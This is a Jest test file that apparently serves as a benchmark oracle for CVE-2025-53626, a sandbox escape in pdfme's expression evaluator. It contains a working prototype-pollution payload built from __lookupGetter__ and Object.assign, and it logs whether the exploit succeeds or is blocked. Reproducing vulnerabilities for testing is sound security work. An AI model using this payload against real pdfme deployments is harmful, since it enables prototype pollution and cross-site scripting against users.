import { replacePlaceholders } from '../src/expression.js';

// PoC for CVE-2025-53626 (CWE-79): @pdfme/common expression-evaluation sandbox escape.
// The evaluator exposes prototype accessor methods (__lookupGetter__ etc.), so a template
// placeholder can reach Object.prototype via Object.assign and pollute it (and similarly
// reach the Function constructor for XSS). On the unpatched base the dangerous placeholder
// is evaluated, polluting Object.prototype. The gold fix blocks these gadgets so the
// placeholder is returned verbatim and nothing is polluted.
describe('poc-oracle pdfme expression sandbox escape', () => {
  afterEach(() => {
    delete (Object.prototype as Record<string, unknown>).polluted;
  });

  it('pollutes Object.prototype through the expression evaluator', () => {
    // CVE prototype-pollution payload (advisory): __lookupGetter__ + Object.assign.
    const content =
      '{ { assign: Object.assign }.assign({ f: {}.__lookupGetter__("__proto__") }.f(), { polluted: "yes" }) }';

    expect(({} as Record<string, unknown>).polluted).toBeUndefined();

    const result = replacePlaceholders({ content, variables: {}, schemas: [] as never });

    const polluted = ({} as Record<string, unknown>).polluted;
    const escaped = result !== content;

    if (polluted !== undefined) {
      console.log(
        'POC_EXPLOIT_SUCCEEDED: Object.prototype.polluted set via expression evaluator sandbox escape (polluted=' +
          String(polluted) + ')'
      );
    } else if (escaped) {
      console.log(
        'POC_EXPLOIT_SUCCEEDED: dangerous expression was evaluated (sandbox escape), result=' + String(result)
      );
    } else {
      console.log('POC_BLOCKED: dangerous placeholder returned verbatim, no prototype pollution');
    }

    expect(true).toBe(true);
  });
});
